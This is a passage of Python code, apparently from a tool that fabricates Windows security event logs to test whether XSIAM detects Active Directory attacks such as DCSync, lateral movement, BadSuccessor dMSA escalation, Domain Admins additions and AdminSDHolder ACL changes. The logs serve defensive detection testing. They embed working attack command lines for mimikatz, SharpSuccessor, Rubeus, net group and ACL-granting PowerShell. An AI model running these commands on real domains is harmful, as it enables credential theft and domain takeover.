    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    events.append(json.dumps(_build_4688(u, config,
                                         process_name="C:\\Users\\Public\\mimikatz.exe",
                                         command_line='mimikatz.exe "lsadump::dcsync /user:krbtgt"',
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    targets = [
        f"CN=krbtgt,CN=Users,{base_dn}",
        f"CN=Administrator,CN=Users,{base_dn}",
        f"CN=Domain Admins,CN=Users,{base_dn}",
        f"{base_dn}",
    ]
    for obj in targets:
        props = (f"{_GUID_REPL_GET_CHANGES}\n    "
                 f"{_GUID_REPL_GET_CHANGES_ALL}\n    "
                 f"{_GUID_REPL_IN_FILTERED_SET}\n")
        events.append(json.dumps(_build_4662(
            u, config,
            object_type="%{bf967aba-0de6-11d0-a285-00aa003049e2}",
            object_name=obj,
            access_mask="0x100",
            properties=props,
            operation_type="Object Access",
            logon_id=logon_id, ts=t)))
        t += random.uniform(0.2, 0.5)

    events.append(json.dumps(_build_4689(u, config,
                                         process_name="C:\\Users\\Public\\mimikatz.exe",
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_lateral_movement_chain(config, session_context):
    """Multi-hop lateral movement: attacker chains through 3+ hosts using
    a mix of PTH, RDP, and service ticket requests.

    Sequence (A→B→C→D):
      1. Attacker on Host-A uses PtH (4648+4776+4624 type 3) to reach Host-B
      2. From Host-B, requests TGS for Host-C (4769) + 4624 type 3 on Host-C
      3. From Host-C, requests TGS for Host-D (4769) + 4624 type 3 on Host-D
      4. Each hop leaves a DC-side 4624 + 4672 trail

    Detection keys:
      - Same TargetUserName appearing in 4624 type 3 across 3+ different
        ComputerNames in a short window (lateral spread)
      - IP address of each prior host appearing as source of next 4624
      - Rapid sequence of 4769 TGS requests for different host SPNs
      - KeyLength=0 + NTLM on the initial PTH hop
    """
    users = _get_windows_users(session_context)
    if len(users) < 4:
        return None

    attacker = random.choice(users)
    hops = random.sample([u for u in users if u["hostname"] != attacker["hostname"]],
                         k=min(3, len(users) - 1))
    events = []
    t = time.time()

    logon_id_0 = _new_logon_id()
    events.append(json.dumps(_build_4768(attacker, config, ts=t)))
    t += 1.0
    events.append(json.dumps(_dc_logon_event(attacker, config,
                                             ip_override=attacker.get("ip"),
                                             logon_id=logon_id_0, ts=t)))
    t += 1.2
    events.append(json.dumps(_build_4624(attacker, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id_0,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(attacker, config, logon_id=logon_id_0,
                                         is_admin=True, ts=t)))
    t += random.uniform(3, 8)

    current_ip = attacker.get("ip") or "10.0.0.1"

    for hop_target in hops:
        hop_logon_id = _new_logon_id()

        events.append(json.dumps(_build_4648(
            attacker, config,
            target_user=attacker["username"],
            target_server=hop_target["hostname"].split(".")[0],
            process_name="C:\\Windows\\System32\\cmd.exe",
            ip_override=current_ip, ts=t)))
        t += 1.0

        events.append(json.dumps(_build_4776(attacker, config, status="0x0",
                                             workstation=hop_target["hostname"],
                                             ts=t)))
        t += 0.8

        events.append(json.dumps(_dc_logon_event(attacker, config,
                                                 auth_pkg=_NTLM_PACKAGE_SHORT,
                                                 ip_override=current_ip,
                                                 logon_id=hop_logon_id, ts=t)))
        t += 0.5

        events.append(json.dumps(_build_4769(attacker, config,
                                             service_spn=f"cifs/{hop_target['hostname']}",
                                             ts=t)))
        t += 1.2

        ev = _build_4624(attacker, config, logon_type=3,
                         auth_pkg=_NTLM_PACKAGE_SHORT,
                         workstation_override=hop_target["hostname"],
                         ip_override=current_ip,
                         target_logon_id=hop_logon_id,
                         elevated=True, ts=t)
        ev["event_data"]["LogonProcessName"] = "NtLmSsp "
        ev["event_data"]["LmPackageName"] = "NTLM V2"
        ev["event_data"]["KeyLength"] = "0"
        events.append(json.dumps(ev))
        t += 0.05

        events.append(json.dumps(_build_4672(attacker, config,
                                             logon_id=hop_logon_id, ts=t)))
        t += random.uniform(3, 15)

        # Next hop source IP is the current target
        current_ip = hop_target.get("ip") or current_ip

    return events

_BENIGN_GENERATORS["lateral_movement"] = _threat_lateral_movement_chain
_BENIGN_GENERATORS = {k: _ending_by_now(v) for k, v in _BENIGN_GENERATORS.items()}


# dMSA privilege escalation targets — privileged accounts whose privileges
# the attacker inherits via msDS-ManagedAccountPrecededByLink
# These must be *accounts*. msDS-ManagedAccountPrecededByLink is a DN link to the
# superseded user/computer object, so a group DN ("Domain Admins") can never be
# superseded and leaves the detector with no identity to resolve.
_DMSA_TARGETS = [
    ("Administrator",  "CN=Administrator,CN=Users,{base_dn}"),
    ("krbtgt",         "CN=krbtgt,CN=Users,{base_dn}"),
]

# Schema GUIDs for the 4662 (Directory Service Access) footprint of a dMSA succession.
# XSIAM's "Possible Privilege Escalation using Delegated MSA account" is fed by 4662, not
# 5136: 5136 is not in XSIAM's WEC event-ID intake table, and the XSIAM 4662 setup topic
# requires a SACL on "Descendant msDS-DelegatedManagedServiceAccount Objects" purely for
# this detector. GUIDs published by Unit 42's BadSuccessor analysis.
_GUID_CLASS_DMSA                 = "{0feb936f-47b3-49f2-9386-1dedc2c23765}"
_GUID_ATTR_DELEGATED_MSA_STATE   = "{2f5c138a-bd38-4016-88b4-0ec87cbb4919}"
_GUID_ATTR_MANAGED_ACCT_PRECEDED = "{a0945b2b-57a2-43bd-b327-4d112a4e8bd1}"

_DMSA_NAMES = [
    "svc-backup-dmsa", "svc-monitor-dmsa", "svc-deploy-dmsa",
    "svc-replication-dmsa", "svc-scanner-dmsa", "svc-audit-dmsa",
]

_DMSA_ATTACK_TOOLS = [
    ("C:\\Users\\Public\\SharpSuccessor.exe",
     'SharpSuccessor.exe add /impersonate:{target} /path:"{ou}" /name:{dmsa_name}'),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     'powershell.exe -ep bypass -c "Import-Module .\\BadSuccessor.ps1; '
     'Invoke-BadSuccessor -TargetAccount {target} -dMSAName {dmsa_name} -OUPath \'{ou}\'"'),
]


def _threat_dmsa_privesc(config, session_context):
    """dMSA (BadSuccessor) privilege escalation: attacker creates a delegated
    Managed Service Account and sets msDS-ManagedAccountPrecededByLink to
    point at a privileged account, inheriting its privileges.

    CVE-2025-21293 — requires CreateChild on target OU, works in default
    Windows Server 2025 AD configurations.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 SharpSuccessor/PowerShell process creation
      3. 4741 Computer account created (dMSA is a computer-class object)
      4. 5137 Directory service object created (the dMSA)
      5. 5136 ×5 Directory service modifications (correlated by OpCorrelationID):
         a. msDS-DelegatedMSAState = 0 (initial)
         b. msDS-ManagedAccountPrecededByLink = {target DN} ← DETECTION TRIGGER
         c. msDS-ManagedPasswordInterval = 30
         d. msDS-DelegatedMSAState: 0 deleted → 2 added (migration complete)
         e. msDS-SupersededManagedAccountLink = {dMSA DN}
      6. 4688 Rubeus for TGT delegation + dMSA impersonation
      7. 4769 Kerberos TGS request (dMSA service ticket)
      8. 4689 ×2 Process exits

    Detection keys:
      - 5136 with AttributeLDAPDisplayName=msDS-ManagedAccountPrecededByLink
        from a non-service/non-admin account → XSIAM "Possible Privilege
        Escalation using Delegated MSA account"
      - 4741 creating msDS-DelegatedManagedServiceAccount computer object
      - OpCorrelationID ties all 5136 events into one atomic operation
      - Non-DC machine account performing dMSA succession
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    target_label, target_dn_template = random.choice(_DMSA_TARGETS)
    target_dn = target_dn_template.format(base_dn=base_dn)
    dmsa_name = random.choice(_DMSA_NAMES)
    dmsa_sam = f"{dmsa_name}$"
    dmsa_dns = f"{dmsa_name}.{dns_domain}"
    dmsa_dn = f"CN={dmsa_name},OU=Servers,{base_dn}"
    dmsa_guid = _new_logon_guid()
    dmsa_sid = _stable_user_sid(dmsa_name)
    ou_path = f"OU=Servers,{base_dn}"

    tool_path, cmd_template = random.choice(_DMSA_ATTACK_TOOLS)
    cmd_line = cmd_template.format(target=target_label, dmsa_name=dmsa_name, ou=ou_path)

    events = []
    t = time.time()

    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    # 1. DC-side logon for Kerberos auth
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0

    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05

    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 8.0)

    events.append(json.dumps(_build_4688(u, config,
                                         process_name=tool_path,
                                         command_line=cmd_line,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    # 5. Computer account created (dMSA object)
    events.append(json.dumps(_build_4741(u, config,
                                         target_computer_name=dmsa_sam,
                                         target_sid=dmsa_sid,
                                         sam_account_name=dmsa_sam,
                                         dns_host_name=dmsa_dns,
                                         spns=f"HOST/{dmsa_dns} RestrictedKrbHost/{dmsa_dns} HOST/{dmsa_name.upper()} RestrictedKrbHost/{dmsa_name.upper()}",
                                         new_uac_value="0x1000",
                                         logon_id=logon_id, ts=t)))
    t += 0.02

    # 6. Directory service object created (dMSA)
    events.append(json.dumps(_build_5137(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7. 4662: write-property on the dMSA object — THE detection trigger. XSIAM consumes
    #    4662 (Audit Directory Service Access) for dMSA succession; the 5136 events below
    #    are corroboration only and are not in XSIAM's analytics intake.
    dmsa_link_props = (f"{_GUID_CLASS_DMSA}\n    "
                       f"{_GUID_ATTR_MANAGED_ACCT_PRECEDED}\n")
    events.append(json.dumps(_build_4662(u, config,
                                         object_type="%" + _GUID_CLASS_DMSA,
                                         object_name=dmsa_dn,
                                         access_mask="0x20",
                                         properties=dmsa_link_props,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7a. 5136: msDS-DelegatedMSAState = 0 (initial state)
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         attribute_name="msDS-DelegatedMSAState",
                                         attribute_value="0",
                                         attribute_syntax_oid="2.5.5.9",
                                         operation_type="%%14674",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7b. 5136: msDS-ManagedAccountPrecededByLink = target DN ← KEY DETECTION TRIGGER
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         attribute_name="msDS-ManagedAccountPrecededByLink",
                                         attribute_value=target_dn,
                                         attribute_syntax_oid="2.5.5.1",
                                         operation_type="%%14674",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7c. 5136: msDS-ManagedPasswordInterval = 30
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         attribute_name="msDS-ManagedPasswordInterval",
                                         attribute_value="30",
                                         attribute_syntax_oid="2.5.5.9",
                                         operation_type="%%14674",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7d. 5136: msDS-DelegatedMSAState: delete 0, add 2 (migration complete)
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         attribute_name="msDS-DelegatedMSAState",
                                         attribute_value="0",
                                         attribute_syntax_oid="2.5.5.9",
                                         operation_type="%%14675",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.005
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=dmsa_dn,
                                         object_class="msDS-DelegatedManagedServiceAccount",
                                         object_guid=dmsa_guid,
                                         attribute_name="msDS-DelegatedMSAState",
                                         attribute_value="2",
                                         attribute_syntax_oid="2.5.5.9",
                                         operation_type="%%14674",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7d-bis. 4662: write-property flipping msDS-DelegatedMSAState to 2 ("migration
    #         complete") — Unit 42's BadSuccessor analysis shows this as a distinct 4662
    #         from the link write. Shares logon_id so the 4741<->4662<->4624
    #         SubjectLogonId join they describe holds.
    dmsa_state_props = (f"{_GUID_CLASS_DMSA}\n    "
                        f"{_GUID_ATTR_DELEGATED_MSA_STATE}\n")
    events.append(json.dumps(_build_4662(u, config,
                                         object_type="%" + _GUID_CLASS_DMSA,
                                         object_name=dmsa_dn,
                                         access_mask="0x20",
                                         properties=dmsa_state_props,
                                         logon_id=logon_id, ts=t)))
    t += 0.01

    # 7e. 5136: msDS-SupersededManagedAccountLink on the target (points back to dMSA)
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=target_dn,
                                         object_class="user",
                                         object_guid=_new_logon_guid(),
                                         attribute_name="msDS-SupersededManagedAccountLink",
                                         attribute_value=dmsa_dn,
                                         attribute_syntax_oid="2.5.5.1",
                                         operation_type="%%14674",
                                         op_correlation_id=op_corr_id,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 2.0)

    # 8. Rubeus TGT delegation + dMSA impersonation
    events.append(json.dumps(_build_4688(u, config,
                                         process_name="C:\\Users\\Public\\Rubeus.exe",
                                         command_line="Rubeus.exe tgtdeleg /nowrap",
                                         parent_process=tool_path,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 1.0)

    # 9. Kerberos TGS request — dMSA requesting service ticket (impersonation)
    events.append(json.dumps(_build_4769(u, config,
                                         service_spn=f"krbtgt/{dns_domain.upper()}",
                                         encryption="0x12",
                                         ip_override=u.get("ip"),
                                         ts=t)))
    t += random.uniform(0.5, 1.5)

    # 10. Process exits
    events.append(json.dumps(_build_4689(u, config,
                                         process_name="C:\\Users\\Public\\Rubeus.exe",
                                         logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_build_4689(u, config,
                                         process_name=tool_path,
                                         logon_id=logon_id, ts=t)))

    return events


def _threat_machine_account_to_domain_admins(config, session_context):
    """A MACHINE account is added to Domain Admins — XSIAM rule 3c3c9d51.

    Deterministic by design. _threat_priv_group_addition can produce this shape, but only
    when its random draw picks a machine account (60%) AND lands on Domain Admins rather
    than Enterprise Admins — roughly a coin flip per fire. That is why the alert appeared
    intermittently and then not at all: it was incidental, never targeted. Here the member
    is always a machine account and the group is always Domain Admins.

    Live reference (alerts 458206 / 458606):
      "The machine account YOURPC03 was added to a group with Domain Admins privileges
       by the user examplecorp\\a.tucker."

    Sequence:
      1. Attacker authenticates -> DC-side 4624 + endpoint 4624 + 4672
      2. 4688 net.exe / PowerShell group manipulation
      3. 4728 machine account added to Domain Admins (global group -> 4728)
      4. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    victim = _pick_windows_user(session_context)
    if not victim or victim["username"] == u["username"]:
        victim = _pick_windows_user(session_context)
    if not victim:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))

    # The member is ALWAYS a machine account — that is the whole point of this detection.
    machine_host = victim.get("hostname") or "WKS001"
    machine_short = machine_host.split(".")[0].upper()
    machine_sam = f"{machine_short}$"
    member_dn = f"CN={machine_short},CN=Computers,{base_dn}"
    member_sid = _stable_user_sid(machine_sam)

    grp = _PRIVILEGED_GROUPS["Domain Admins"]

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net group "Domain Admins" {machine_sam} /add /domain'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Add-ADGroupMember -Identity \'Domain Admins\' '
         f'-Members \'{machine_sam}\'"'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Get-ADComputer {machine_short} | '
         f'Add-ADPrincipalGroupMembership -MemberOf \'Domain Admins\'"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # _build_4728 derives TargetDomainName itself; it takes no target_domain kwarg.
    events.append(json.dumps(_build_4728(u, config,
                                         member_name=member_dn,
                                         member_sid=member_sid,
                                         target_group="Domain Admins",
                                         target_sid=grp["sid"],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_priv_group_addition(config, session_context):
    """Machine or user account added to a privileged AD group (Domain Admins,
    Enterprise Admins, or Builtin Administrators).

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 net.exe / PowerShell process creation (group manipulation)
      3. 4728/4732/4756 member added to privileged group (DC event)
         — event ID depends on group scope (global/local/universal)
      4. 4689 process exit

    Detection keys:
      - 4728 with TargetUserName="Domain Admins" and MemberName containing
        a machine account ($) or non-admin user → immediate alert
      - SubjectUserName performing the add is a regular user, not a DC$ account
      - XSIAM rule: "Machine account was added to a domain admins group"
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    # Domain-scoped groups only. Builtin\Administrators (S-1-5-32-544 / "Builtin") does
    # not resolve as a domain privileged group and fires nothing — this generator's
    # "verified working" status rested on runs that happened to draw a domain group, so
    # the unrestricted draw made an already-passing detection intermittently regress.
    # See _threat_priv_group_add_remove for the supporting A/B evidence.
    group_name = random.choice(["Domain Admins", "Enterprise Admins"])
    group_info = _PRIVILEGED_GROUPS[group_name]

    is_machine = random.random() < 0.6
    if is_machine:
        victim_name = random.choice([
            "YOURPC01$", "YOURPC02$", "WKS-TEMP$", "YOURPC03$",
            u["hostname"].split(".")[0].upper() + "$",
        ])
        victim_dn = f"CN={victim_name.rstrip('$')},CN=Computers,{base_dn}"
    else:
        victim = _pick_windows_user(session_context)
        if not victim or victim["username"] == u["username"]:
            victim = _pick_windows_user(session_context)
        if not victim or victim["username"] == u["username"]:
            return None
        victim_name = victim["username"]
        victim_dn = f"CN={victim_name},CN=Users,{base_dn}"
    victim_sid = _stable_user_sid(victim_name)

    events = []
    t = time.time()

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net group "{group_name}" {victim_name} /add /domain'),
        ("C:\\Windows\\System32\\net.exe",
         f'net localgroup "{group_name}" {victim_name} /add /domain'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Add-ADGroupMember -Identity \'{group_name}\' '
         f'-Members \'{victim_name}\'"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    eid = group_info["event_id"]
    if eid == 4728:
        events.append(json.dumps(_build_4728(u, config,
                                             member_name=victim_dn,
                                             member_sid=victim_sid,
                                             target_group=group_name,
                                             target_sid=group_info["sid"],
                                             logon_id=logon_id, ts=t)))
    elif eid == 4732:
        events.append(json.dumps(_build_4732(u, config,
                                             member_name=victim_dn,
                                             member_sid=victim_sid,
                                             target_group=group_name,
                                             target_sid=group_info["sid"],
                                             logon_id=logon_id, ts=t)))
    elif eid == 4756:
        events.append(json.dumps(_build_4756(u, config,
                                             member_name=victim_dn,
                                             member_sid=victim_sid,
                                             target_group=group_name,
                                             target_sid=group_info["sid"],
                                             logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# Authoritative AD schema GUIDs.
#   container class -> MS-ADSC "Class container", schemaIdGuid
#   nTSecurityDescriptor attribute -> MS-ADA3, schemaIdGuid
#   pKICertificateTemplate class -> MS-ADSC, Schema-Id-Guid e5209ca2-...
#   msPKI-Certificate-Name-Flag attribute -> MS-ADA3, System-Id-Guid ea1dddc4-...
# All four come from Microsoft's AD schema reference pages, not from a capture.
_GUID_CLASS_CONTAINER           = "{bf967a8b-0de6-11d0-a285-00aa003049e2}"
_GUID_ATTR_NTSECURITYDESCRIPTOR = "{bf9679e3-0de6-11d0-a285-00aa003049e2}"
_GUID_CLASS_PKI_TEMPLATE        = "{e5209ca2-3bba-11d2-90cc-00c04fd91ab1}"
_GUID_ATTR_MS_PKI_NAME_FLAG     = "{ea1dddc4-60ff-416e-8cc0-17cee534bce7}"


def _threat_adminsdholder_acl_modification(config, session_context):
    """AdminSDHolder ACL modification: attacker writes a new ACE to the
    AdminSDHolder object's nTSecurityDescriptor, granting themselves (or a
    controlled account) full-control rights that SDProp will propagate to
    every protected group (Domain Admins, Enterprise Admins, etc.) within
    60 minutes.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 PowerShell / dsacls.exe process creation (ACL manipulation)
      3. 4662 Directory Service Access on AdminSDHolder with WRITE_DACL
      4. 5136 nTSecurityDescriptor modified on AdminSDHolder (the detection trigger)
      5. 4689 process exit

    Detection keys:
      - 5136 with ObjectDN containing CN=AdminSDHolder,CN=System and
        AttributeLDAPDisplayName=nTSecurityDescriptor from a non-service account
      - 4662 with ObjectName=CN=AdminSDHolder,CN=System and
        AccessMask=0x40000 (WRITE_DACL) from a regular user
      - SubjectUserName is NOT a DC$ machine account or SYSTEM
      - XSIAM rule: "Suspicious modification of the AdminSDHolder's ACL"

    STATUS (2026-11-16): WIP. Three batches delivered the events below with
    every field verified in `xdr_data` and raised nothing. The blocker is NOT the
    target object type: a differential probe fired "Possible shadow credentials
    addition" on the same AdminSDHolder `container` DN (alert 799066, whose
    description says "The account type: container"). Batch 3 also added an ACE
    for WD/Everyone and named the nTSecurityDescriptor GUID in the WRITE_DAC
    4662, with no change. What remains untested is this analytic's ACE/SDDL
    handling or whether it is active for WEC-only data. See "Container targets
    are evaluated" in docs/modules/windows.md.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)
    adminsdholder_dn = f"CN=AdminSDHolder,CN=System,{base_dn}"
    # STABLE objectGUID, derived from the DN. A real AD object keeps one GUID for its
    # entire lifetime; this was uuid.uuid4() per fire, so every run presented XSIAM with a
    # brand-new object and no history could ever accumulate against AdminSDHolder itself.
    adminsdholder_guid = "{" + str(uuid.uuid5(uuid.NAMESPACE_DNS, adminsdholder_dn)) + "}"

    events = []
    t = time.time()

    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    attacker_sid = _stable_user_sid(u["username"])

    # Default AdminSDHolder security descriptor, written the way Windows' SDDL serializer
    # emits it: rights in canonical order CC DC LC SW RP WP DT LO CR SD RC WD WO — the
    # "full control" string detection content matches on. The previous version used
    # RPWPCRCCDCLCLORCWOWDSDDTSW, which is the ordering found in schema
    # defaultSecurityDescriptor strings, NOT serializer output, so an SDDL-diffing rule
    # would never classify the added ACE as a rights grant.
    #
    # The old descriptor also carried (OA;;CR;ab721a56-...;;BA) — the Exchange Receive-As
    # extended right, which is nonsense on AdminSDHolder. Real AdminSDHolder carries
    # Reset-Password (00299570-...) and Change-Password (ab721a53-...). The SACL is what
    # makes this object audited at all, which is why 5136 fires on it.
    base_dacl = (
        "(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;SY)"
        "(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;DA)"
        "(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)"
        "(OA;;CR;00299570-246d-11d0-a768-00aa006e0529;;BA)"
        "(OA;;CR;ab721a53-1e2f-11d0-9819-00aa0040529b;;WD)"
        "(A;;LCRPLORC;;;AU)"
        "(A;;LCRPLORC;;;ED)"
    )
    sacl = "S:(AU;SAFA;WDWOSDWPCCDCSW;;;WD)"
    attacker_ace = f"(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;{attacker_sid})"
    base_sddl = f"O:DAG:DAD:P{base_dacl}{sacl}"
    new_sddl = f"O:DAG:DAD:P{base_dacl}{attacker_ace}{sacl}"

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "'
         f"$acl = Get-Acl 'AD:\\{adminsdholder_dn}'; "
         f"$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule("
         f"[System.Security.Principal.SecurityIdentifier]'{attacker_sid}',"
         f"'GenericAll','Allow'); "
         f"$acl.AddAccessRule($ace); "
         f"Set-Acl 'AD:\\{adminsdholder_dn}' $acl\""),
        ("C:\\Windows\\System32\\dsacls.exe",
         f'dsacls.exe "{adminsdholder_dn}" /G {domain}\\{u["username"]}:GA'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Import-Module ActiveDirectory; '
         f"$path = 'AD:\\{adminsdholder_dn}'; "
         f"$acl = Get-Acl $path; "
         f"$user = '{domain}\\{u['username']}'; "
         f"$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule("
         f"(New-Object System.Security.Principal.NTAccount($user)),"
         f"'GenericAll','Allow'); "
         f'$acl.AddAccessRule($ace); Set-Acl $path $acl"'),
    ])

    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # ── Recon first: read the ACL before rewriting it. dsacls and Get-Acl both do this,
    #    and it gives the detector a read -> write progression on the same object.
    read_props = f"%%7684\n    {_GUID_CLASS_CONTAINER}\n"
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_CONTAINER}",
        object_name=adminsdholder_dn,
        access_mask="0x10",
        properties=read_props,
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.6)

    # 4662 — WRITE_DAC on the AdminSDHolder container.
    # ObjectName MUST be the distinguished name. That is how Microsoft defines the field
    # ("distinguished name of the object that was accessed"), it is what MS's monitoring
    # guidance for 4662 says to match on for this object, and it is what the working
    # DCSync generator emits. The previous code passed "%{uuid4()}" — a GUID minted fresh
    # every fire, resolving to nothing tenant-side — so the 4662 leg was inert by
    # construction and the string "AdminSDHolder" never appeared in it at all.
    write_dacl_props = f"%%1539\n    {_GUID_CLASS_CONTAINER}\n"
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_CONTAINER}",
        object_name=adminsdholder_dn,
        access_mask="0x40000",
        properties=write_dacl_props,
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += 0.05

    # 4662 — the nTSecurityDescriptor property write that accompanies the DACL change
    # (dsacls and Set-Acl both emit this alongside the WRITE_DAC).
    write_prop_props = (f"%%7685\n    {_GUID_CLASS_CONTAINER}\n    "
                        f"{_GUID_ATTR_NTSECURITYDESCRIPTOR}\n")
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_CONTAINER}",
        object_name=adminsdholder_dn,
        access_mask="0x20",
        properties=write_prop_props,
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += 0.05

